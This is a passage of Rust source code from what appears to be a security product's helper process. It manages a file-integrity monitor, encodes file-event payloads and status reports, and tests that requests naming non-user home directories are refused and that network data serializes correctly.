    // From the take to the store: a start never overlaps another start or a
    // stop, so a second start (another home) takes and stops the first one's
    // watcher instead of storing over it.
    let _lifecycle = FIM_LIFECYCLE.lock().await;
    // The previous monitor's store follower stops with it.
    crate::fim_support::stop_following_stores().await;
    // The running watcher is taken out under FIM_WATCHER's lock; it is
    // stopped, and the new one started, on the blocking pool without that
    // lock (the readers never wait on a start): the start waits up to
    // seconds for Endpoint Security and registers every root with the OS.
    let previous = FIM_WATCHER.write().await.take();
    let started = run_blocking("start_file_monitor", move || {
        if let Some(watcher) = previous {
            watcher.stop();
            #[cfg(test)]
            blocking_probe::enter("start_file_monitor.previous_stopped");
        }
        crate::fim_support::stop_transcript_capture();

        let user_home_path = (!user_home.is_empty()).then(|| std::path::Path::new(&user_home));
        // Explicit paths keep every event; the default roots are split by the
        // catalog (`watch_roots_early_drop`), as on the standalone path.
        let watch_roots = crate::fim_support::resolve_fim_watch_roots(
            &raw_paths,
            user_home_path,
            FimMode::Desktop,
        );

        // The own checks' probe files are judged in the temp directories of
        // the user this monitor watches.
        let mut config = make_config();
        config.own_check_temp_dirs = crate::fim_support::own_check_temp_dirs(user_home_path);
        // Held by a guard until the store: a watcher dropped before it (a
        // panic from here on, the task dropped at shutdown) is stopped.
        let started = FimWatcher::start_with_roots(watch_roots, config).map(UnstoredWatcher::new);
        if started.is_ok() {
            #[cfg(test)]
            blocking_probe::enter("start_file_monitor.started");
            crate::fim_support::start_transcript_capture(user_home_path);
        }
        started
    })
    .await?;
    match started {
        Ok(watcher) => {
            let mut slot = FIM_WATCHER.write().await;
            let watcher = watcher.into_stored();
            let roots_generation = watcher.roots_generation();
            *slot = Some(watcher);
            drop(slot);
            info!("File monitor started via helper");
            // The transcript stores follow the helper's params from now on
            // (a refresh, the switches held at the helper's start), on this
            // monitor (the shared function the standalone core runs too).
            crate::fim_support::follow_stores(FIM_WATCHER.clone(), roots_generation, stores_home)
                .await;
            Ok("".to_string())
        }
        Err(e) => {
            error!("Failed to start file monitor: {}", e);
            order_error(&format!("start_file_monitor failed: {}", e), false)
        }
    }
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
pub async fn utility_stop_file_monitor() -> Result<String> {
    // A task of its own, as the start: a stop whose caller went away still
    // stops the watcher it took out.
    tokio::spawn(stop_file_monitor_detached())
        .await
        .map_err(|e| join_error("stop_file_monitor", e))?
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
async fn stop_file_monitor_detached() -> Result<String> {
    let _in_flight = crate::helper_watchdog::track_order(
        "stop_file_monitor (detached)",
        crate::helper_watchdog::SLOW_UTILITY_ORDER,
    );
    let _lifecycle = FIM_LIFECYCLE.lock().await;
    // The monitor's store follower stops with it.
    crate::fim_support::stop_following_stores().await;
    // Taken out under FIM_WATCHER's lock, stopped on the blocking pool
    // without it.
    let previous = FIM_WATCHER.write().await.take();
    run_blocking("stop_file_monitor", move || {
        if let Some(watcher) = previous {
            watcher.stop();
            info!("File monitor stopped via helper");
        }
        crate::fim_support::stop_transcript_capture();
    })
    .await?;
    Ok("".to_string())
}

/// Bincode payload returned by `utility_get_file_events`. Both the helper
/// (sender, in this file) and the core (`helper_tx_utility::utility_get_file_events`
/// typed wrapper, the receiver) reference this same struct so the wire format
/// stays bit-identical.
///
/// `events` is either the full snapshot (`incremental == false`) or only the
/// subset whose `last_modified` is strictly newer than the helper-side cursor
/// stored in `FimWatcher::last_get_file_events_fetch_timestamp`
/// (`incremental == true`). The core merges incremental deltas into its own
/// `app_fim_cache` (an `Arc<FimEventStore>`), mirroring how the capture pipeline
/// merges incremental session deltas. `excluded_uids`: in an incremental
/// reply, the events the store kept out since the cursor
/// (`FimEventStore::exclude_own_check_files`: the probe files of this
/// product's own checks, judged once their writer settled), which the core
/// drops from its copy; empty in a full snapshot.
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
pub struct FimEventsPayload {
    pub events: Vec<flodbadd::fim_events::FimEvent>,
    pub is_monitoring: bool,
    pub watch_paths: Vec<String>,
    pub event_count: u64,
    pub last_event_time: Option<String>,
    pub has_suspicious_events: bool,
    pub cursor_now: chrono::DateTime<chrono::Utc>,
    pub incremental: bool,
    pub excluded_uids: Vec<String>,
}

/// The version tag before the encoded file-events payload:
/// `<tag>base64(bincode(FimEventsPayload))`. bincode is positional, so a
/// reader decodes only the `FimEvent` and `FimEventsPayload` layout of its
/// own build, and the tag names the layout this one is. Builds before the
/// tag (2.3.3 and earlier) send none. The tag ends with a character outside
/// the base64 alphabet: a reader built before it fails at its base64 step on
/// every tagged payload, where a payload of another layout could otherwise
/// decode by chance and be misread. Change the version with every change of
/// either layout; the core requires the tag of its own build. `fimev4:`
/// (2.4.0): `LayoutHashMeasurement::writer_image_path` and
/// `writer_image_prefix_patched_bytes`.
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
pub const FIM_EVENTS_PAYLOAD_TAG: &str = "fimev4:";

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
pub async fn utility_get_file_events(incremental: bool) -> Result<String> {
    let start = Instant::now();
    let now = chrono::Utc::now();

    // Snapshot only what we need under the FIM_WATCHER read lock, then drop
    // the guard. The Tier-3 fallback in backfill_missing_process_attribution
    // probes live processes via lsof / sysinfo, which can stall on macOS
    // sandbox / SIP boundaries. Holding FIM_WATCHER.read() across that work
    // starves utility_start_file_monitor / utility_stop_file_monitor writers
    // (Sentry: EDAMAME-HELPER-1HP).
    //
    // We also clone the watcher's store + watch_paths + monitoring flag here,
    // and call `watcher.get_events(incremental)` AFTER dropping the read guard
    // by carrying the cursor lock through the cloned store/state path.
    let snapshot_inputs = {
        let guard = FIM_WATCHER.read().await;
        guard.as_ref().map(|watcher| {
            (
                watcher.store_arc(),
                watcher
                    .watch_paths()
                    .iter()
                    .map(|p| p.to_string_lossy().to_string())
                    .collect::<Vec<_>>(),
                watcher.is_running(),
                watcher.fetch_cursor(),
            )
        })
    };

    // Mirror `FlodbaddCapture::get_sessions(incremental: bool)`: read the
    // previous cursor, fetch deltas, then advance the cursor. The cursor is
    // an async lock: read before the blocking work and written after it,
    // never held across it.
    let (inputs, cursor) = match snapshot_inputs {
        Some((store, watch_paths, is_monitoring, cursor)) => {
            let prev_cursor = *cursor.read().await;
            (
                Some(FileEventsInputs {
                    store,
                    watch_paths,
                    is_monitoring,
                    prev_cursor,
                }),
                Some(cursor),
            )
        }
        None => (None, None),
    };

    // The attribution backfill (its Tier 3 probes live open handles and
    // process details per path), the copy of the events and their encoding:
    // on the blocking pool.
    let (returned_events, encoded) = run_blocking("get_file_events", move || {
        let payload = file_events_payload(inputs, incremental, now);
        // bincode + base64, same envelope as utility_get_sessions, so the gRPC
        // string-only channel can carry binary payloads end-to-end.
        (payload.events.len(), encode_bincode_base64(&payload))
    })
    .await?;
    if let Some(cursor) = cursor {
        *cursor.write().await = now;
    }

    let (encoded, bincode_len) = match encoded {
        Ok((encoded, bincode_len)) => (format!("{FIM_EVENTS_PAYLOAD_TAG}{encoded}"), bincode_len),
        Err(e) => {
            error!("Error serializing FIM events to bincode: {}", e);
            return order_error(
                &format!("error serializing FIM events to bincode: {}", e),
                false,
            );
        }
    };
    let elapsed_ms = start.elapsed().as_millis();

    // Polled at 1 Hz, so an empty result is just a heartbeat and stays at debug.
    if returned_events == 0 {
        tracing::debug!(
            "Returning no FIM events, incremental: {}, size: {} bytes (bincode: {} bytes, total: {}ms)",
            incremental,
            encoded.len(),
            bincode_len,
            elapsed_ms
        );
    } else {
        info!(
            "Returning {} FIM events, incremental: {}, size: {} bytes (bincode: {} bytes, total: {}ms)",
            returned_events,
            incremental,
            encoded.len(),
            bincode_len,
            elapsed_ms
        );
    }

    Ok(encoded)
}

/// What `utility_get_file_events` read from the running watcher under its
/// locks, for the part of the order that runs on the blocking pool.
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
struct FileEventsInputs {
    store: Arc<flodbadd::fim_events::FimEventStore>,
    watch_paths: Vec<String>,
    is_monitoring: bool,
    prev_cursor: chrono::DateTime<chrono::Utc>,
}

/// The attribution backfill of `utility_get_file_events`: its Tier 3 probes
/// live open handles and process details per path, so it runs inside the
/// order's blocking work. Backfill mutates the store and bumps
/// `last_modified` on affected events so the next incremental tick picks
/// them up automatically.
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
fn backfill_attribution(store: &flodbadd::fim_events::FimEventStore) {
    #[cfg(test)]
    blocking_probe::enter("get_file_events.backfill");
    flodbadd::fim::backfill_missing_process_attribution(
        store,
        FIM_PROCESS_ATTRIBUTION_BACKFILL_LIMIT,
    );
}

/// The reply of `utility_get_file_events`: the store's events after the
/// attribution backfill (all of them, or those modified after the cursor),
/// or the empty reply of a helper that runs no watcher.
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
fn file_events_payload(
    inputs: Option<FileEventsInputs>,
    incremental: bool,
    now: chrono::DateTime<chrono::Utc>,
) -> FimEventsPayload {
    let Some(FileEventsInputs {
        store,
        watch_paths,
        is_monitoring,
        prev_cursor,
    }) = inputs
    else {
        return FimEventsPayload {
            events: vec![],
            is_monitoring: false,
            watch_paths: vec![],
            event_count: 0,
            last_event_time: None,
            has_suspicious_events: false,
            cursor_now: now,
            incremental,
            excluded_uids: vec![],
        };
    };

    backfill_attribution(&store);

    let events = if incremental {
        store.get_events_modified_since(prev_cursor)
    } else {
        store.get_all_events()
    };
    // Read after the events: an event excluded meanwhile is in both, and
    // the reader drops the copy it just merged.
    let excluded_uids = if incremental {
        store.excluded_since(prev_cursor)
    } else {
        vec![]
    };
    let event_count = store.event_count() as u64;
    let last_event_time = events.first().map(|e| e.last_modified.to_rfc3339());
    let has_suspicious = store.has_suspicious_events();

    FimEventsPayload {
        events,
        is_monitoring,
        watch_paths,
        event_count,
        last_event_time,
        has_suspicious_events: has_suspicious,
        cursor_now: now,
        incremental,
        excluded_uids,
    }
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
pub async fn utility_get_file_monitor_status() -> Result<String> {
    // Same pattern as utility_get_file_events: snapshot under the lock,
    // drop the guard, then serialize. This call is invoked very frequently
    // (~4 Hz) by the core's fim_event_sync_task; keeping it lock-cheap
    // prevents it from competing with start/stop_file_monitor writers.
    let snapshot_inputs = {
        let guard = FIM_WATCHER.read().await;
        guard.as_ref().map(|watcher| {
            (
                watcher.store_arc(),
                watcher.is_running(),
                watcher
                    .watch_paths()
                    .iter()
                    .map(|p| p.to_string_lossy().to_string())
                    .collect::<Vec<_>>(),
                watcher.delivery_status(),
            )
        })
    };

    // `delivery`: whether events still reach the watcher (its delivery
    // probe); the core reads a status without it as unmeasured delivery.
    // `attribution`: what the monitor's writer attribution dropped (its
    // deferred lookups, the ETW access record's bound); a status without it
    // comes from an older helper. `writer_outcomes`: how the lookups of the
    // sensitive writes ended (`flodbadd::fim::FimWriterOutcomes`).
    // `sensor_loss_reports`: how often the kernel sensor behind the writers
    // reported lost events (`flodbadd::fim::sensor_loss_reports`), and
    // `generic_opens_not_graded`: the process opens the Windows stream left
    // out for their spelling (`flodbadd::l7_etw::generic_opens_not_graded`).
    // `own_check_files_excluded`: the probe
    // files of this product's own checks the store kept out
    // (`FimEventStore::exclude_own_check_files`). `own_check_adoption`:
    // whether this process can take over the checks the application
    // reports (its own image's signer) and the reports refused without it
    // (`fim_support::own_check_adoption_status`, null off Windows).
    // The newest timestamp is a pass over the whole store, whose shards the
    // sensor threads write, and the own signer a verification: on the
    // blocking pool.
    run_blocking("get_file_monitor_status", move || {
        let own_check_adoption = crate::fim_support::own_check_adoption_status();
        let status = match snapshot_inputs {
            Some((store, is_running, watch_paths, delivery)) => serde_json::json!({
                "is_monitoring": is_running,
                "watch_paths": watch_paths,
                "event_count": store.event_count() as u64,
                "last_event_time": store.latest_timestamp().map(|ts| ts.to_rfc3339()),
                "delivery": delivery,
                "attribution": flodbadd::fim::attribution_counters(),
                "writer_outcomes": flodbadd::fim::writer_outcomes(),
                "sensor_loss_reports": flodbadd::fim::sensor_loss_reports(),
                "generic_opens_not_graded": flodbadd::l7_etw::generic_opens_not_graded(),
                "own_check_files_excluded": store.own_check_files_excluded(),
                "own_check_adoption": own_check_adoption,
            }),
            None => serde_json::json!({
                "is_monitoring": false,
                "watch_paths": [],
                "event_count": 0,
                "last_event_time": null,
                "delivery": null,
                "attribution": null,
                "writer_outcomes": null,
                "sensor_loss_reports": null,
                "generic_opens_not_graded": null,
                "own_check_files_excluded": null,
                "own_check_adoption": own_check_adoption,
            }),
        };
        serde_json::to_string(&status)
            .map_err(|e| anyhow::anyhow!("Failed to serialize FIM status: {}", e))
    })
    .await?
}

/// Take over the checks the application launched and reports, each on what
/// this process measures of it (`fim_support::adopt_reported_own_checks`).
/// `processes`: JSON `[{"pid", "created"}]`. Answers `{"adopted", "refused",
/// "pending"}`.
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
pub async fn utility_record_own_check_processes(processes: &str) -> Result<String> {
    let processes: Vec<flodbadd::own_checks::OwnCheckProcess> = serde_json::from_str(processes)?;
    let adoption = crate::fim_support::adopt_reported_own_checks(&processes);
    Ok(serde_json::to_string(&adoption)?)
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
pub async fn utility_clear_file_events() -> Result<String> {
    // Snapshot the store handle, drop the guard, then clear. Keeps writers
    // (start/stop_file_monitor) unblocked even if the underlying clear ends
    // up doing more work than expected.
    let store_arc = {
        let guard = FIM_WATCHER.read().await;
        guard.as_ref().map(|w| w.store_arc())
    };
    if let Some(store) = store_arc {
        store.clear();
        info!("File events cleared via helper");
    }
    Ok("".to_string())
}

#[cfg(test)]
mod tests {
    use super::*;
    use chrono::{TimeZone, Utc};

    /// `get_capture_run` answers what the core reads: here a capture that was
    /// never started, with nothing running and nothing ended.
    #[cfg(all(
        any(target_os = "macos", target_os = "linux", target_os = "windows"),
        feature = "packetcapture"
    ))]
    #[tokio::test]
    async fn the_capture_run_is_answered_as_the_core_reads_it() {
        let answer = utility_get_capture_run().await.expect("an answer");
        let run: flodbadd::capture_end::CaptureRun =
            serde_json::from_str(&answer).expect("the capture's own type");
        assert_eq!(run, flodbadd::capture_end::CaptureRun::default());
    }

    /// The error reports a capture order that failed makes: none when the
    /// capture logged the cause itself, one otherwise. The answer reads the
    /// same either way, as before the two were told apart.
    #[cfg(feature = "packetcapture")]
    #[test]
    fn a_capture_failure_the_capture_logged_is_no_error_report() {
        use flodbadd::capture_start::CaptureStartCause;
        use std::sync::atomic::{AtomicUsize, Ordering};
        use tracing_subscriber::prelude::*;

        struct CountErrors(Arc<AtomicUsize>);
        impl<S: tracing::Subscriber> tracing_subscriber::Layer<S> for CountErrors {
            fn on_event(
                &self,
                event: &tracing::Event<'_>,
                _context: tracing_subscriber::layer::Context<'_, S>,
            ) {
                if *event.metadata().level() == tracing::Level::ERROR {
                    self.0.fetch_add(1, Ordering::SeqCst);
                }
            }
        }

        // A second one alive: tracing then asks each subscriber about a line
        // that another thread reaches first, not that thread alone.
        let _second = tracing::Dispatch::new(tracing_subscriber::registry());
        let message = "Capture task(s) failed to start after 53ms (tasks=0).";
        for (error, reports) in [
            (
                CaptureStartError::new(CaptureStartCause::NoMatchingInterface, message).into(),
                0,
            ),
            (
                CaptureStartError::new(CaptureStartCause::DeviceListFailed, message).into(),
                0,
            ),
            (anyhow::anyhow!(message), 1),
        ] {
            let errors = Arc::new(AtomicUsize::new(0));
            let subscriber = tracing_subscriber::registry().with(CountErrors(errors.clone()));
            let answer = tracing::subscriber::with_default(subscriber, || {
                capture_order_error("start", &error)
            });
            assert_eq!(errors.load(Ordering::SeqCst), reports, "{error:?}");
            assert_eq!(
                answer.expect_err("a failed order").to_string(),
                format!("Order error : capture start failed: {message}")
            );
        }
        let restart = capture_order_error("restart", &anyhow::anyhow!("no"));
        assert_eq!(
            restart.expect_err("a failed order").to_string(),
            "Order error : capture restart failed: no"
        );
    }

    /// The helper's file monitor follows its transcript stores from its
    /// start (the function the standalone core's monitor runs), and its stop
    /// ends the following. Read from this file's source: a start in a test
    /// would watch the account's home.
    #[cfg(feature = "fim")]
    #[test]
    fn the_helper_monitor_follows_its_stores_from_its_start_to_its_stop() {
        let source = include_str!("helper_rx_utility.rs");
        let body = |name: &str, end: &str| {
            let start = source
                .find(&format!("pub async fn {name}("))
                .unwrap_or_else(|| panic!("{name}"));
            let stop = start + source[start..].find(end).unwrap_or_else(|| panic!("{end}"));
            &source[start..stop]
        };
        let start = body(
            "utility_start_file_monitor",
            "pub async fn utility_stop_file_monitor(",
        );
        let installed = start
            .find("*slot = Some(watcher);")
            .expect("the watcher is installed");
        let follows = start
            .find("crate::fim_support::follow_stores(")
            .expect("the start follows the stores");
        assert!(installed < follows, "it follows the installed watcher");
        assert!(start.contains("let roots_generation = watcher.roots_generation();"));
        // The previous follower stops under the lifecycle lock, before the
        // previous watcher is taken out: a start or stop never overlaps it.
        let lifecycle = start
            .find("let _lifecycle = FIM_LIFECYCLE.lock().await;")
            .expect("the start holds the lifecycle lock");
        let unfollowed = start
            .find("crate::fim_support::stop_following_stores().await;")
            .expect("the start stops the previous follower");
        let taken = start
            .find("FIM_WATCHER.write().await.take()")
            .expect("the start takes the previous watcher out");
        assert!(lifecycle < unfollowed && unfollowed < taken);
        let stop = body("utility_stop_file_monitor", "Ok(\"\".to_string())");
        let lifecycle = stop
            .find("let _lifecycle = FIM_LIFECYCLE.lock().await;")
            .expect("the stop holds the lifecycle lock");
        let unfollowed = stop
            .find("crate::fim_support::stop_following_stores().await;")
            .expect("the stop ends the following");
        assert!(lifecycle < unfollowed);
    }
    use flodbadd::sessions::DomainResolutionType;
    use flodbadd::sessions::{
        Protocol, Session, SessionFilter, SessionInfo, SessionStats, SessionStatus, WhitelistState,
    };
    use macaddr::MacAddr6;
    use serde_json;
    use std::net::{IpAddr, Ipv4Addr};

    /// A read of the harnesses' launch that panics answers with
    /// `join_error`'s text: the panic's own message can quote a path under
    /// the user's home, and the reply reaches the core's log. The slot is
    /// released on unwind: the next read takes it.
    #[tokio::test]
    #[serial_test::serial(launch_read_slot)]
    async fn a_panicking_print_mode_read_keeps_its_text_out_of_the_reply() {
        blocking_probe::arm_panic("harness_print_mode");
        let error = utility_harness_print_mode("[]")
            .await
            .unwrap_err()
            .to_string();
        blocking_probe::disarm("harness_print_mode");
        assert_eq!(error, "harness_print_mode task panicked");
        assert!(crate::harness_launch::take_launch_read_slot().is_some());
    }

    /// While an earlier read of the harnesses' launch has not ended, an
    /// order answers no process at once (each harness unmeasured); once it
    /// ended, the order measures again, one answer per query.
    #[tokio::test]
    #[serial_test::serial(launch_read_slot)]
    async fn a_print_mode_order_waits_for_no_read_still_running() {
        let own = std::process::id();
        let start = flodbadd::process_events::process_start_ms(own).unwrap_or(0);
        let queries = serde_json::to_string(&vec![crate::harness_launch::PrintModeQuery {
            pid: own,
            start_ms: start,
            agent_type: "codex".to_string(),
        }])
        .unwrap();
        let held = crate::harness_launch::take_launch_read_slot().expect("no read in flight");
        for _ in 0..2 {
            let answered = utility_harness_print_mode(&queries).await.unwrap();
            let answers: Vec<crate::harness_launch::PrintModeAnswer> =
                serde_json::from_str(&answered).unwrap();
            assert!(answers.is_empty());
        }
        // The orders held back left the earlier read's slot held.
        assert!(crate::harness_launch::take_launch_read_slot().is_none());
        drop(held);
        let answered = utility_harness_print_mode(&queries).await.unwrap();
        let answers: Vec<crate::harness_launch::PrintModeAnswer> =
            serde_json::from_str(&answered).unwrap();
        assert_eq!(answers.len(), 1);
        // The read ended: the slot was released with it.
        assert!(crate::harness_launch::take_launch_read_slot().is_some());
    }

    #[tokio::test]
    async fn the_helper_instance_is_one_per_process_and_round_trips() {
        let first = helper_instance().clone();
        assert_eq!(helper_instance(), &first, "stable within the process");
        assert_eq!(first.pid, std::process::id());
        assert_eq!(first.version, CARGO_PKG_VERSION);
        assert!(uuid::Uuid::parse_str(&first.instance_id).is_ok());
        let json = utility_helper_instance().await.expect("serializes");
        let parsed: HelperInstanceInfo = serde_json::from_str(&json).expect("the core parses it");
        assert_eq!(parsed, first);
    }

    #[test]
    fn test_require_caller_home_rejects_empty() {
        let err = require_caller_home("", "collect_agent_transcripts").unwrap_err();
        let msg = err.to_string();
        assert!(
            msg.contains("collect_agent_transcripts"),
            "error must name the order: {}",
            msg
        );
        assert!(
            msg.contains("no home directory"),
            "error must say why: {}",
            msg
        );
    }

    #[test]
    fn test_require_caller_home_rejects_whitespace_only() {
        for home in [" ", "\t", "\n", "  \t \n "] {
            let err = require_caller_home(home, "detect_agent_clis")
                .expect_err("whitespace-only home must be rejected");
            assert!(
                err.to_string().contains("detect_agent_clis"),
                "error must name the order for {:?}: {}",
                home,
                err
            );
        }
    }

    #[test]
    fn test_require_caller_home_error_mentions_each_order() {
        // Every agent-surface order threads its own name through so a rejected
        // call is attributable in the helper log.
        for order in [
            "collect_agent_transcripts",
            "detect_agent_clis",
            "run_agent_cli_insight",
            "run_agent_cli_fix_interactive",
        ] {
            let err = require_caller_home("", order).unwrap_err().to_string();
            assert!(
                err.starts_with(order),
                "{:?} should start with {:?}",
                err,
                order
            );
        }
    }

    /// The refusal of a home, with the order's name and the reason.
    fn refused_home(home: &std::path::Path, order: &str) -> String {
        let err = require_caller_home(&home.to_string_lossy(), order)
            .expect_err("not an account's home")
            .to_string();
        assert!(
            err.starts_with(&format!("{order}: not a user account's home directory: ")),
            "{}",
            err
        );
        err
    }

    /// A directory that is no account's home is refused, whoever the
    /// process: a directory this process made (root's when it runs as root,
    /// its own account's otherwise, never a profile on Windows), one that
    /// does not exist, and the system's own directories.
    #[test]
    fn test_require_caller_home_refuses_a_directory_that_is_not_an_accounts_home() {
        let made = tempfile::tempdir().unwrap();
        refused_home(made.path(), "collect_agent_transcripts");
        let inside = made.path().join("nested");
        std::fs::create_dir(&inside).unwrap();
        refused_home(&inside, "read_instruction_content");
        let missing = made
            .path()
            .join("edamame-require-caller-home-does-not-exist");
        refused_home(&missing, "detect_agent_clis");
        #[cfg(unix)]
        for system in ["/", "/usr", "/etc"] {
            refused_home(std::path::Path::new(system), "collect_agent_visibility");
        }
        #[cfg(windows)]
        {
            let windows = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into());
            refused_home(std::path::Path::new(&windows), "collect_agent_visibility");
            refused_home(std::path::Path::new(r"C:\"), "collect_agent_visibility");
        }
    }

    /// The reader sits behind the same check: no home, no reading.
    #[tokio::test]
    async fn the_folders_of_a_home_that_is_no_accounts_are_not_read() {
        let made = tempfile::tempdir().unwrap();
        let args = |home: &str| serde_json::json!({ "home": home }).to_string();
        for home in ["", &made.path().to_string_lossy()] {
            let refused = utility_collect_agent_folders("claude_code", &args(home))
                .await
                .expect_err("not an account's home")
                .to_string();
            assert!(refused.starts_with("collect_agent_folders"), "{refused}");
        }
        assert!(utility_collect_agent_folders("claude_code", "{}")
            .await
            .is_err());
    }

    /// The home of root or of a system account is refused.
    #[test]
    fn test_require_caller_home_refuses_a_system_accounts_home() {
        #[cfg(unix)]
        {
            use uzers::os::unix::UserExt;
            // Root, and the first system accounts the user database has
            // (`daemon` is uid 1 on macOS and Linux).
            for uid in [0, 1] {
                let Some(account) = uzers::get_user_by_uid(uid) else {
                    continue;
                };
                let home = account.home_dir();
                if home.is_dir() {
                    refused_home(home, "collect_agent_transcripts");
                }
            }
        }
        #[cfg(windows)]
        {
            // SYSTEM's profile is in the profile list, under a service SID. A
            // list entry without the account's `Sid` value reads as no
            // profile: refused as well.
            let windows = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into());
            let profile = std::path::Path::new(&windows).join(r"system32\config\systemprofile");
            if profile.is_dir() {
                let err = refused_home(&profile, "collect_agent_transcripts");
                assert!(
                    err.contains("is not a user account") || err.contains("no user profile"),
                    "{}",
                    err
                );
            }
        }
    }

    /// The home of this test's own account is accepted, as the record names
    /// it; as root it is root's, and refused.
    #[test]
    fn test_require_caller_home_accepts_the_users_own_home() {
        #[cfg(unix)]
        {
            use uzers::os::unix::UserExt;
            // SAFETY: geteuid has no preconditions and cannot fail.
            let euid = unsafe { libc::geteuid() };
            let Some(account) = uzers::get_user_by_uid(euid) else {
                return;
            };
            let home = account.home_dir().to_path_buf();
            if !home.is_dir() {
                return;
            }
            if euid == 0 {
                refused_home(&home, "detect_agent_clis");
                return;
            }
            let got = require_caller_home(&home.to_string_lossy(), "detect_agent_clis")
                .expect("the account's own home");
            assert_eq!(got, home);
            // macOS: the same directory through the data volume's firmlink
            // is the same home, and the order gets the record's path.
            #[cfg(target_os = "macos")]
            {
                let data = std::path::Path::new("/System/Volumes/Data")
                    .join(home.strip_prefix("/").unwrap_or(&home));
                if data.is_dir() {
                    let got = require_caller_home(&data.to_string_lossy(), "detect_agent_clis")
                        .expect("the firmlinked path of the account's home");
                    assert_eq!(got, home);
                }
            }
        }
        #[cfg(windows)]
        {
            let Some(home) = dirs::home_dir() else {
                return;
            };
            match require_caller_home(&home.to_string_lossy(), "detect_agent_clis") {
                Ok(got) => assert!(
                    got.to_string_lossy()
                        .eq_ignore_ascii_case(&home.to_string_lossy()),
                    "{} vs {}",
                    got.display(),
                    home.display()
                ),
                // A test run by a service identity (a runner as SYSTEM) has
                // a service's profile as its home.
                Err(e) => assert!(e.to_string().contains("is not a user account"), "{}", e),
            }
        }
    }

    #[test]
    fn test_arp_resolve_serialization_format() {
        let mac1 = MacAddr6::new(0x00, 0x11, 0x22, 0x33, 0x44, 0x55);
        let mac2 = MacAddr6::new(0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF);
        let data: Vec<(String, Ipv4Addr, MacAddr6)> = vec![
            ("eth0".to_string(), "192.168.1.100".parse().unwrap(), mac1),
            ("eth1".to_string(), "10.0.0.50".parse().unwrap(), mac2),
        ];

        // Manually convert MacAddr6 to String before serialization, mirroring utility_arp_resolve
        let data_serializable: Vec<(String, String, String)> = data
            .into_iter()
            .map(|(iface, ip, mac)| (iface, ip.to_string(), mac.to_string()))
            .collect();

        let json_string = serde_json::to_string(&data_serializable).unwrap();

        // Expected format: MAC is a string (lowercase hex)
        let expected_json = r#"[["eth0","192.168.1.100","00:11:22:33:44:55"],["eth1","10.0.0.50","AA:BB:CC:DD:EE:FF"]]"#;
        assert_eq!(json_string, expected_json);
    }

    #[test]
    fn test_mdns_resolve_serialization_format() {
        let mac1 = MacAddr6::new(0x11, 0x22, 0x33, 0x44, 0x55, 0x66);
        let ip1: IpAddr = "192.168.1.101".parse().unwrap();
        let data: Vec<(IpAddr, String, MacAddr6, Vec<String>)> = vec![(
            ip1,
            "mydevice.local".to_string(),
            mac1,
            vec![
                "_http._tcp.local".to_string(),
                "_service._udp.local".to_string(),
            ],
        )];

        // Manually convert MacAddr6 to String before serialization, mirroring utility_mdns_resolve
        let data_serializable: Vec<(IpAddr, String, String, Vec<String>)> = data
            .into_iter()
            .map(|(ip, hostname, mac, services)| (ip, hostname, mac.to_string(), services))
            .collect();

        let json_string = serde_json::to_string(&data_serializable).unwrap();

        // Expected format: MAC is a string
        let expected_json = r#"[["192.168.1.101","mydevice.local","11:22:33:44:55:66",["_http._tcp.local","_service._udp.local"]]]"#;
        assert_eq!(json_string, expected_json);
    }

    #[test]
    fn test_boolean_serialization() {
        let bool_true_str = true.to_string();
        assert_eq!(bool_true_str, "true");

        let bool_false_str = false.to_string();
        assert_eq!(bool_false_str, "false");
    }

    #[test]
    fn test_session_filter_serialization() {
        let filter = SessionFilter::LocalOnly;
        let json_string = serde_json::to_string(&filter).unwrap();
        // Enums like SessionFilter serialize directly to their variant name as a string
        let expected_json = r#""LocalOnly""#;
        assert_eq!(json_string, expected_json);
    }

    #[test]
    fn test_session_info_vec_serialization() {
        // Create a minimal SessionInfo for testing serialization
        let session_info = SessionInfo {
            session: Session {
                protocol: Protocol::TCP,
                src_ip: "192.168.1.1".parse().unwrap(),
                src_port: 12345,
                dst_ip: "8.8.8.8".parse().unwrap(),
                dst_port: 53,
            },
            status: SessionStatus {
                // Provide default or minimal values
                active: true,
                added: true,
                activated: true,
                deactivated: false,
            },
            stats: SessionStats {
                start_time: Utc.with_ymd_and_hms(2023, 1, 1, 12, 0, 0).unwrap(),
                end_time: None,
                last_activity: Utc.with_ymd_and_hms(2023, 1, 1, 12, 5, 0).unwrap(),
                inbound_bytes: 100,
                outbound_bytes: 200,
                orig_pkts: 2,
                resp_pkts: 1,
                orig_ip_bytes: 240,
                resp_ip_bytes: 160,
                history: "ShAD".to_string(),
                conn_state: Some("ESTABLISHED".to_string()),
                missed_bytes: 0,
                average_packet_size: 0.0,
                inbound_outbound_ratio: 0.0,
                segment_count: 0,
                current_segment_start: Utc.with_ymd_and_hms(2023, 1, 1, 12, 0, 0).unwrap(),
                last_segment_end: None,
                segment_interarrival: 0.0,
                total_segment_interarrival: 0.0,
                in_segment: false,
                segment_timeout: 5.0,
            },
            is_local_src: true,
            is_local_dst: false,
            is_self_src: false,
            is_self_dst: false,
            src_domain: None,
            dst_domain: Some("dns.google".to_string()),
            src_domain_type: DomainResolutionType::Forward,
            dst_domain_type: DomainResolutionType::Forward,
            dst_name_confirmation: Default::default(),
            dst_service: Some("dns".to_string()),
            l7: None,
            src_asn: None,
            dst_asn: None,
            is_whitelisted: WhitelistState::Unknown,
            criticality: "low".to_string(),
